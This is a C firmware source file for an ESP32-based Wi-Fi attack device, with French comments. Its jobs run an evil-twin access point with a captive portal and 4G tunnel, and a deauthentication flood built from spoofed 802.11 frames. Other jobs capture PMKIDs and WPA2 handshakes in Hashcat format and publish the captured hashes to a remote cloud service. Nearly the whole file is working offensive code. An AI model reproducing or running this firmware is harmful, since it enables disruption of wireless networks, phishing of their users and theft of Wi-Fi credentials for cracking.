#include <stdbool.h>
#include <stdint.h>
#include <string.h>
#include "esp_log.h"
#include "esp_attr.h"
#include "esp_wifi.h"
#include "esp_event.h"
#include "esp_netif.h"
#include "esp_timer.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "freertos/event_groups.h"
#include "radio.h"
#include "jobs.h"
#include "portal.h"
#include "eapol.h"
#include "cloud.h"
#include "app_config.h"

// F15 : travaux exécutés par radio_task. Ils ne touchent ni au mode Wi-Fi (fait par l'arbitre)
// ni au scan : ils utilisent la radio qui leur est prêtée, puis rendent la main.

static const char *TAG = "jobs";

/* ------------------------------ Portail ------------------------------- */

struct portal_arg {
    char ssid[33];
    bool nat;                       // tunnel NAPT SoftAP -> 4G
};

_Static_assert(sizeof(struct portal_arg) <= RADIO_JOB_ARG_MAX, "paramètres evil trop grands pour la file");

static esp_err_t job_evil(void *arg)
{
    const struct portal_arg *a = (const struct portal_arg *)arg;
    const char *ssid = (a != NULL) ? a->ssid : AP_SSID;
    const bool nat = (a != NULL) && a->nat;
    esp_err_t e = portal_wifi_start(ssid, 0);
    if (e != ESP_OK) {
        return e;
    }
    e = portal_dns_start();
    if (e != ESP_OK) {
        portal_wifi_stop();
        return e;
    }
    e = portal_http_start();
    if (e != ESP_OK) {
        portal_dns_stop();
        portal_wifi_stop();
        return e;
    }
    bool nat_on = false;
    if (nat) {
        // Portail captif conservé : si le tunnel n'est pas disponible (NAPT non compilé, pas
        // d'adresse sur le SoftAP), le travail reste utile au lieu d'échouer.
        nat_on = portal_nat_start() == ESP_OK;
        if (!nat_on) {
            ESP_LOGW(TAG, "evil twin : tunnel NAT demandé mais non actif, portail captif seul");
        }
    }
    ESP_LOGW(TAG, "evil twin : SoftAP \"%s\" sur %s%s", ssid, PORTAL_AP_IP_ADDR,
             nat_on ? " + tunnel NAPT 4G" : "");
    // Avec le tunnel, l'activité des clients ne passe pas par le portail HTTP : seule la durée
    // demandée arrête le travail (l'échéance de l'arbitre le borne de toute façon).
    while (!radio_should_stop()) {
        if (!nat_on && portal_idle_s() >= (uint32_t)MAINT_TIMEOUT_S) {
            ESP_LOGI(TAG, "portail inactif depuis %d s : fermeture", MAINT_TIMEOUT_S);
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(500));
        radio_wdt_reset();
    }
    portal_nat_stop();
    portal_http_stop();
    portal_dns_stop();
    portal_wifi_stop();
    return ESP_OK;
}

/* ------------------------------- Pause -------------------------------- */

static esp_err_t job_idle(void *arg)
{
    (void)arg;
    while (!radio_should_stop()) {
        vTaskDelay(pdMS_TO_TICKS(500));
        radio_wdt_reset();
    }
    return ESP_OK;
}

/* ------------------------------- Deauth -------------------------------- */

struct deauth_arg {
    uint8_t bssid[6];
    uint8_t client[6];
    bool have_client;
    uint8_t channel;
    uint32_t dur_s;
};

_Static_assert(sizeof(struct deauth_arg) <= RADIO_JOB_ARG_MAX, "paramètres deauth trop grands pour la file");

static bool parse_mac(const char *s, uint8_t out[6])
{
    if (s == NULL || strlen(s) < 17) {
        return false;
    }
    for (int i = 0; i < 6; i++) {
        unsigned v = 0;
        for (int k = 0; k < 2; k++) {
            char c = s[i * 3 + k];
            unsigned d;
            if (c >= '0' && c <= '9') {
                d = (unsigned)(c - '0');
            } else if (c >= 'a' && c <= 'f') {
                d = (unsigned)(c - 'a' + 10);
            } else if (c >= 'A' && c <= 'F') {
                d = (unsigned)(c - 'A' + 10);
            } else {
                return false;
            }
            v = (v << 4) | d;
        }
        if (i < 5 && s[i * 3 + 2] != ':') {
            return false;
        }
        out[i] = (uint8_t)v;
    }
    return true;
}

static int build_mgmt(uint8_t f[26], uint8_t subtype, const uint8_t bssid[6],
                      const uint8_t da[6], uint16_t seq, uint8_t reason)
{
    memset(f, 0, 26);
    f[0] = subtype;                                // 0xC0 deauth, 0xA0 disassoc
    f[1] = 0x00;
    memcpy(f + 4, da, 6);                          // destinataire
    memcpy(f + 10, bssid, 6);                      // émetteur = BSSID usurpé
    memcpy(f + 16, bssid, 6);                      // BSSID
    f[22] = (uint8_t)((seq & 0x0F) << 4);
    f[23] = (uint8_t)(seq >> 4);
    f[24] = reason;
    return 26;
}

static esp_err_t job_deauth(void *arg)
{
    const struct deauth_arg *a = (const struct deauth_arg *)arg;
    esp_err_t e = esp_wifi_set_channel(a->channel, WIFI_SECOND_CHAN_NONE);
    if (e != ESP_OK) {
        ESP_LOGE(TAG, "deauth : canal %u refusé (%s)", (unsigned)a->channel, esp_err_to_name(e));
        return e;
    }
    static const uint8_t bcast[6] = { 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF };
    uint8_t frame[26];
    uint16_t seq = 0;
    uint32_t sent = 0, tx_total = 0, tx_err = 0;
    esp_err_t first_err = ESP_OK;
    int64_t end = esp_timer_get_time() + (int64_t)a->dur_s * 1000000;
    ESP_LOGW(TAG, "deauth : %02x:%02x:%02x:%02x:%02x:%02x canal %u, %u s",
             (unsigned)a->bssid[0], (unsigned)a->bssid[1], (unsigned)a->bssid[2],
             (unsigned)a->bssid[3], (unsigned)a->bssid[4], (unsigned)a->bssid[5],
             (unsigned)a->channel, (unsigned)a->dur_s);
    while (!radio_should_stop() && esp_timer_get_time() < end) {
        for (int i = 0; i < DEAUTH_BURST; i++) {
            esp_err_t tx;
            tx_total++;
            build_mgmt(frame, 0xC0, a->bssid, bcast, seq++, 7);          // deauth broadcast
            tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, (int)sizeof frame, false);
            if (tx != ESP_OK) { tx_err++; if (first_err == ESP_OK) first_err = tx; }
            tx_total++;
            build_mgmt(frame, 0xA0, a->bssid, bcast, seq++, 8);          // disassoc broadcast
            tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, (int)sizeof frame, false);
            if (tx != ESP_OK) { tx_err++; if (first_err == ESP_OK) first_err = tx; }
            if (a->have_client) {
                tx_total++;
                build_mgmt(frame, 0xC0, a->bssid, a->client, seq++, 7);
                tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, (int)sizeof frame, false);
                if (tx != ESP_OK) { tx_err++; if (first_err == ESP_OK) first_err = tx; }
                tx_total++;
                build_mgmt(frame, 0xA0, a->bssid, a->client, seq++, 8);
                tx = esp_wifi_80211_tx(WIFI_IF_STA, frame, (int)sizeof frame, false);
                if (tx != ESP_OK) { tx_err++; if (first_err == ESP_OK) first_err = tx; }
            }
            if (i + 1 < DEAUTH_BURST) {                                  // pas d'attente après la rafale
                vTaskDelay(pdMS_TO_TICKS(DEAUTH_BURST_MS));
            }
        }
        sent += DEAUTH_BURST;
        // DEAUTH_PERIOD_MS est l'écart entre deux rafales (fin de l'une, début de la suivante),
        // pas une période début-à-début : une rafale dure (DEAUTH_BURST - 1) * DEAUTH_BURST_MS,
        // soit 300 ms ici. Retrancher DEAUTH_BURST * DEAUTH_BURST_MS (320 ms) de DEAUTH_PERIOD_MS
        // (100 ms) donnait donc toujours le plancher de 1 ms : c'est la pause elle-même qu'on applique.
        vTaskDelay(pdMS_TO_TICKS(DEAUTH_PERIOD_MS));
        radio_wdt_reset();
    }
    // sent ne compte que les rafales complètes : une rafale interrompue n'est ni un succès ni un échec.
    uint32_t tx_ok = tx_total - tx_err;
    // Aucune rafale (arrêt immédiat) n'est pas un échec ; en revanche, si toutes les émissions d'une
    // rafale ont échoué, l'erreur doit remonter au lieu d'un ESP_OK trompeur.
    esp_err_t ret = (sent > 0 && tx_ok == 0 && first_err != ESP_OK) ? first_err : ESP_OK;
    if (ret != ESP_OK) {
        ESP_LOGE(TAG, "deauth : aucune trame transmise sur %u tentative(s) (%s)", tx_total,
                 esp_err_to_name(ret));
    } else {
        ESP_LOGW(TAG, "deauth : terminé, %u cycles, %u/%u tx ok, %u erreur(s)%s%s", sent, tx_ok, tx_total,
                 tx_err, first_err != ESP_OK ? ", premier code " : "",
                 first_err != ESP_OK ? esp_err_to_name(first_err) : "");
    }
    return ret;
}

/* -------------------------------- PMKID -------------------------------- */

struct pmkid_arg {
    uint8_t bssid[6];
    uint8_t channel;
    uint32_t timeout_s;
    char ssid[33];
};

_Static_assert(sizeof(struct pmkid_arg) <= RADIO_JOB_ARG_MAX, "paramètres pmkid trop grands pour la file");

static esp_err_t job_pmkid(void *arg)
{
    const struct pmkid_arg *a = (const struct pmkid_arg *)arg;
    eapol_capture_t res;
    esp_err_t e = eapol_pmkid_capture(a->bssid, a->ssid, a->channel, a->timeout_s, &res);
    const bool found = (e == ESP_OK);
    esp_err_t pub = cloud_publish_pmkid(a->bssid, a->ssid, found ? res.hash : "", found);
    if (pub != ESP_OK) {
        ESP_LOGW(TAG, "PMKID : publication de l'ack impossible (%s)", esp_err_to_name(pub));
    }
    if (found) {
        ESP_LOGI(TAG, "PMKID : %s", res.hash);   // ligne recopiable à la main depuis le moniteur
    }
    return e;
}

/* --------------------------- Handshake WPA2 ---------------------------- */

// Capture d'une paire M1+M2 (Hashcat 22000 type 02) : le moteur EAPOL fixe le canal, écoute en
// promiscuous et réveille les clients déjà associés par des rafales de deauth (même trame 0xC0 que
// le travail deauth). Le hash est publié sur ack par cloud_publish_handshake().

struct handshake_arg {
    uint8_t bssid[6];
    uint8_t channel;
    uint32_t timeout_s;
    char ssid[33];
};

_Static_assert(sizeof(struct handshake_arg) <= RADIO_JOB_ARG_MAX, "paramètres handshake trop grands pour la file");

static void mac_str(char *out, const uint8_t mac[6])
{
    static const char HEX[] = "0123456789abcdef";
    for (int i = 0; i < 6; i++) {
        out[i * 3] = HEX[mac[i] >> 4];
        out[i * 3 + 1] = HEX[mac[i] & 0x0F];
        out[i * 3 + 2] = (i < 5) ? ':' : '\0';
    }
}

static esp_err_t job_handshake(void *arg)
{
    const struct handshake_arg *a = (const struct handshake_arg *)arg;
    eapol_capture_t res;
    esp_err_t e = eapol_handshake_capture(a->bssid, a->ssid, a->channel, a->timeout_s, &res);
    if (e != ESP_OK) {
        ESP_LOGW(TAG, "handshake : aucune paire M1+M2 sur « %s » (%s)", a->ssid, esp_err_to_name(e));
        return e;
    }
    char bssid_str[18];
    char sta_str[18];
    mac_str(bssid_str, res.bssid);
    mac_str(sta_str, res.sta);
    ESP_LOGW(TAG, "handshake : paire M1+M2 capturée (client %s)", sta_str);
    const esp_err_t pub = cloud_publish_handshake(bssid_str, a->ssid, sta_str, res.hash);
    if (pub != ESP_OK) {
        ESP_LOGW(TAG, "handshake : publication du hash impossible (%s)", esp_err_to_name(pub));
    }
    return e;
}

/* --------------------------- Capture unifiée --------------------------- */

// PMKID d'abord (association avec mot de passe factice, aucun client coupé), puis repli
// automatique sur la paire M1+M2 dans la même fenêtre d'écoute. Le type du hash capturé décide du
// format d'ack : cmd « pmkid » (WPA*01*) ou cmd « handshake » (WPA*02*).

struct capture_arg {
    uint8_t bssid[6];
    uint8_t channel;
    uint32_t timeout_s;
    char ssid[33];
};

_Static_assert(sizeof(struct capture_arg) <= RADIO_JOB_ARG_MAX, "paramètres capture trop grands pour la file");

static esp_err_t job_capture(void *arg)
{
    const struct capture_arg *a = (const struct capture_arg *)arg;
    eapol_capture_t res;
    esp_err_t e = eapol_capture_wpa(a->bssid, a->ssid, a->channel, a->timeout_s, &res);
    if (e != ESP_OK) {
        ESP_LOGW(TAG, "capture : aucun hash pour « %s » (%s)", a->ssid, esp_err_to_name(e));
        return e;
    }
    esp_err_t pub;
    if (res.type == EAPOL_CAP_PMKID) {
        ESP_LOGW(TAG, "capture : PMKID WPA*01* obtenu");
        pub = cloud_publish_pmkid(res.bssid, a->ssid, res.hash, true);
    } else {
        char bssid_str[18];
        char sta_str[18];
        mac_str(bssid_str, res.bssid);
        mac_str(sta_str, res.sta);
        ESP_LOGW(TAG, "capture : handshake WPA*02* obtenu (client %s)", sta_str);
        pub = cloud_publish_handshake(bssid_str, a->ssid, sta_str, res.hash);
    }
    if (pub != ESP_OK) {
        ESP_LOGW(TAG, "capture : publication du hash impossible (%s)", esp_err_to_name(pub));
    }
    return e;
}

/* -------------------------------- STA --------------------------------- */

#define BIT_GOT_IP  (1u << 0)
#define BIT_FAIL    (1u << 1)

struct sta_arg {
    char ssid[33];
    char pass[64];
    uint32_t timeout_s;
};

_Static_assert(sizeof(struct sta_arg) <= RADIO_JOB_ARG_MAX, "paramètres STA trop grands pour la file");
static EventGroupHandle_t s_sta_eg;

static void on_wifi_event(void *arg, esp_event_base_t base, int32_t id, void *data)
{
    (void)arg; (void)base; (void)data;
    if (id == WIFI_EVENT_STA_DISCONNECTED && s_sta_eg != NULL) {
        xEventGroupSetBits(s_sta_eg, BIT_FAIL);
    }
}

static void on_ip_event(void *arg, esp_event_base_t base, int32_t id, void *data)
{
    (void)arg; (void)base; (void)data;
    if (id == IP_EVENT_STA_GOT_IP && s_sta_eg != NULL) {
        xEventGroupSetBits(s_sta_eg, BIT_GOT_IP);
    }
}

static esp_err_t job_sta(void *arg)
{
    const struct sta_arg *a = arg;
    esp_err_t err = ESP_ERR_NO_MEM;

    s_sta_eg = xEventGroupCreate();
    if (s_sta_eg == NULL) {
        return ESP_ERR_NO_MEM;
    }
    err = esp_event_handler_register(WIFI_EVENT, WIFI_EVENT_STA_DISCONNECTED, on_wifi_event, NULL);
    if (err != ESP_OK) {
        vEventGroupDelete(s_sta_eg);
        s_sta_eg = NULL;
        return err;
    }
    err = esp_event_handler_register(IP_EVENT, IP_EVENT_STA_GOT_IP, on_ip_event, NULL);
    if (err != ESP_OK) {
        esp_event_handler_unregister(WIFI_EVENT, WIFI_EVENT_STA_DISCONNECTED, on_wifi_event);
        vEventGroupDelete(s_sta_eg);
        s_sta_eg = NULL;
        return err;
    }

    wifi_config_t w = { 0 };
    strlcpy((char *)w.sta.ssid, a->ssid, sizeof w.sta.ssid);
    strlcpy((char *)w.sta.password, a->pass, sizeof w.sta.password);
    w.sta.threshold.authmode = WIFI_AUTH_OPEN;

    err = esp_wifi_set_config(WIFI_IF_STA, &w);
    if (err != ESP_OK) {
        goto done;
    }
    ESP_LOGW(TAG, "STA \"%s\" : tentative (le scan est en pause)", a->ssid);
    err = esp_wifi_connect();
    if (err != ESP_OK) {
        goto done;
    }

    int64_t deadline = esp_timer_get_time() + (int64_t)a->timeout_s * 1000000;
    err = ESP_ERR_TIMEOUT;
    while (esp_timer_get_time() < deadline) {
        EventBits_t b = xEventGroupWaitBits(s_sta_eg, BIT_GOT_IP | BIT_FAIL, pdTRUE, pdFALSE,
                                            pdMS_TO_TICKS(1000));
        if (b & BIT_GOT_IP) {
            err = ESP_OK;
            break;
        }
        if (b & BIT_FAIL) {
            err = ESP_FAIL;
            break;
        }
        if (radio_should_stop()) {
            break;
        }
        radio_wdt_reset();
    }
    ESP_LOGI(TAG, "STA \"%s\" : %s", a->ssid, esp_err_to_name(err));

done:
    // Désabonner AVANT de déconnecter : sinon l'évènement DISCONNECTED peut arriver sur un groupe détruit.
    esp_event_handler_unregister(IP_EVENT, IP_EVENT_STA_GOT_IP, on_ip_event);
    esp_event_handler_unregister(WIFI_EVENT, WIFI_EVENT_STA_DISCONNECTED, on_wifi_event);
    esp_wifi_disconnect();
    wifi_config_t clear = { 0 };                       // évite une reconnexion automatique après le travail
    esp_wifi_set_config(WIFI_IF_STA, &clear);
    vEventGroupDelete(s_sta_eg);
    s_sta_eg = NULL;
    esp_netif_t *ppp = esp_netif_get_handle_from_ifkey("PPP_DEF");   // clé de ESP_NETIF_DEFAULT_PPP()
    if (ppp != NULL) {
        esp_netif_set_default_netif(ppp);              // la 4G redevient la route par défaut (F15-T5)
    }
    return err;
}

/* ------------------------------ Soumissions --------------------------- */

esp_err_t job_submit_deauth(const char *bssid, const char *client, uint32_t channel, uint32_t dur_s)
{
    uint8_t mac[6];
    uint8_t cli[6];
    if (!parse_mac(bssid, mac)) {
        return ESP_ERR_INVALID_ARG;
    }
    bool have_client = (client != NULL && client[0] != '\0');
    if (have_client && !parse_mac(client, cli)) {
        return ESP_ERR_INVALID_ARG;
    }
    if (channel < WIFI_CHANNEL_MIN || channel > WIFI_CHANNEL_MAX) {
        return ESP_ERR_INVALID_ARG;
    }
    if (dur_s == 0) {
        dur_s = DEAUTH_DEFAULT_S;
    }
    if (dur_s > DEAUTH_MAX_S) {
        dur_s = DEAUTH_MAX_S;
    }
    struct deauth_arg arg = { 0 };
    memcpy(arg.bssid, mac, 6);
    arg.have_client = have_client;
    if (have_client) {
        memcpy(arg.client, cli, 6);
    }
    arg.channel = (uint8_t)channel;
    arg.dur_s = dur_s;
    const radio_job_t job = {
        .name = "deauth",
        .needs = WIFI_MODE_STA,
        .run = job_deauth,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = dur_s + 2,
    };
    return radio_submit(&job);
}

esp_err_t job_submit_pmkid(const char *bssid, const char *ssid, uint32_t channel, uint32_t timeout_s)
{
    uint8_t mac[6];
    if (!parse_mac(bssid, mac)) {
        return ESP_ERR_INVALID_ARG;
    }
    if (ssid == NULL || ssid[0] == '\0' || strlen(ssid) > 32) {
        return ESP_ERR_INVALID_ARG;
    }
    if (channel < WIFI_CHANNEL_MIN || channel > WIFI_CHANNEL_MAX) {
        return ESP_ERR_INVALID_ARG;
    }
    if (timeout_s == 0) {
        timeout_s = PMKID_TIMEOUT_S;
    }
    if (timeout_s > PMKID_TIMEOUT_MAX_S) {
        timeout_s = PMKID_TIMEOUT_MAX_S;
    }
    struct pmkid_arg arg = { 0 };
    memcpy(arg.bssid, mac, 6);
    strlcpy(arg.ssid, ssid, sizeof arg.ssid);
    arg.channel = (uint8_t)channel;
    arg.timeout_s = timeout_s;
    const radio_job_t job = {
        .name = "pmkid",
        .needs = WIFI_MODE_STA,
        .run = job_pmkid,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = timeout_s + 5,          // marge pour l'association et le nettoyage
    };
    return radio_submit(&job);
}

esp_err_t job_submit_handshake(const char *bssid, const char *ssid, uint32_t channel, uint32_t timeout_s)
{
    uint8_t mac[6];
    if (!parse_mac(bssid, mac)) {
        return ESP_ERR_INVALID_ARG;
    }
    if (ssid == NULL || ssid[0] == '\0' || strlen(ssid) > 32) {
        return ESP_ERR_INVALID_ARG;
    }
    if (channel < WIFI_CHANNEL_MIN || channel > WIFI_CHANNEL_MAX) {
        return ESP_ERR_INVALID_ARG;
    }
    if (timeout_s == 0) {
        timeout_s = HANDSHAKE_TIMEOUT_S;
    }
    if (timeout_s > HANDSHAKE_MAX_S) {
        timeout_s = HANDSHAKE_MAX_S;
    }
    struct handshake_arg arg = { 0 };
    memcpy(arg.bssid, mac, 6);
    strlcpy(arg.ssid, ssid, sizeof arg.ssid);
    arg.channel = (uint8_t)channel;
    arg.timeout_s = timeout_s;
    const radio_job_t job = {
        .name = "handshake",
        .needs = WIFI_MODE_STA,
        .run = job_handshake,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = timeout_s + HANDSHAKE_MARGIN_S,
    };
    return radio_submit(&job);
}

esp_err_t job_submit_capture(const char *bssid, const char *ssid, uint32_t channel, uint32_t timeout_s)
{
    uint8_t mac[6];
    if (!parse_mac(bssid, mac)) {
        return ESP_ERR_INVALID_ARG;
    }
    if (ssid == NULL || ssid[0] == '\0' || strlen(ssid) > 32) {
        return ESP_ERR_INVALID_ARG;
    }
    if (channel < WIFI_CHANNEL_MIN || channel > WIFI_CHANNEL_MAX) {
        return ESP_ERR_INVALID_ARG;
    }
    if (timeout_s == 0) {
        timeout_s = CAPTURE_TIMEOUT_S;
    }
    if (timeout_s > CAPTURE_MAX_S) {
        timeout_s = CAPTURE_MAX_S;
    }
    struct capture_arg arg = { 0 };
    memcpy(arg.bssid, mac, 6);
    strlcpy(arg.ssid, ssid, sizeof arg.ssid);
    arg.channel = (uint8_t)channel;
    arg.timeout_s = timeout_s;
    const radio_job_t job = {
        .name = "capture",
        .needs = WIFI_MODE_STA,
        .run = job_capture,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = timeout_s + CAPTURE_MARGIN_S,
    };
    return radio_submit(&job);
}

esp_err_t job_submit_evil(const char *ssid, uint32_t dur_s, bool nat)
{
    if (ssid == NULL || ssid[0] == '\0' || strlen(ssid) > 32) {
        return ESP_ERR_INVALID_ARG;
    }
    struct portal_arg arg = { 0 };
    strlcpy(arg.ssid, ssid, sizeof arg.ssid);
    arg.nat = nat;
    const radio_job_t job = {
        .name = "evil",
        .needs = WIFI_MODE_APSTA,
        .run = job_evil,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = dur_s ? dur_s : MAINT_TIMEOUT_S,
    };
    return radio_submit(&job);
}

esp_err_t job_submit_pause(void)
{
    const radio_job_t job = {
        .name = "pause",
        .needs = WIFI_MODE_STA,
        .run = job_idle,
        .arg = NULL,
        .arg_size = 0,
        .max_s = 0,
    };
    return radio_submit(&job);
}

esp_err_t job_submit_sta(const char *ssid, const char *pass, uint32_t timeout_s)
{
    if (ssid == NULL || ssid[0] == '\0' || strlen(ssid) > 32) {
        return ESP_ERR_INVALID_ARG;
    }
    if (pass != NULL && strlen(pass) > 63) {
        return ESP_ERR_INVALID_ARG;
    }
    struct sta_arg arg = { 0 };
    strlcpy(arg.ssid, ssid, sizeof arg.ssid);
    if (pass != NULL) {
        strlcpy(arg.pass, pass, sizeof arg.pass);
    }
    arg.timeout_s = timeout_s ? timeout_s : STA_TIMEOUT_S;
    const radio_job_t job = {
        .name = "sta",
        .needs = WIFI_MODE_STA,          // une connexion STA n'a pas besoin du SoftAP
        .run = job_sta,
        .arg = &arg,
        .arg_size = sizeof arg,
        .max_s = arg.timeout_s + 5,
    };
    return radio_submit(&job);
}
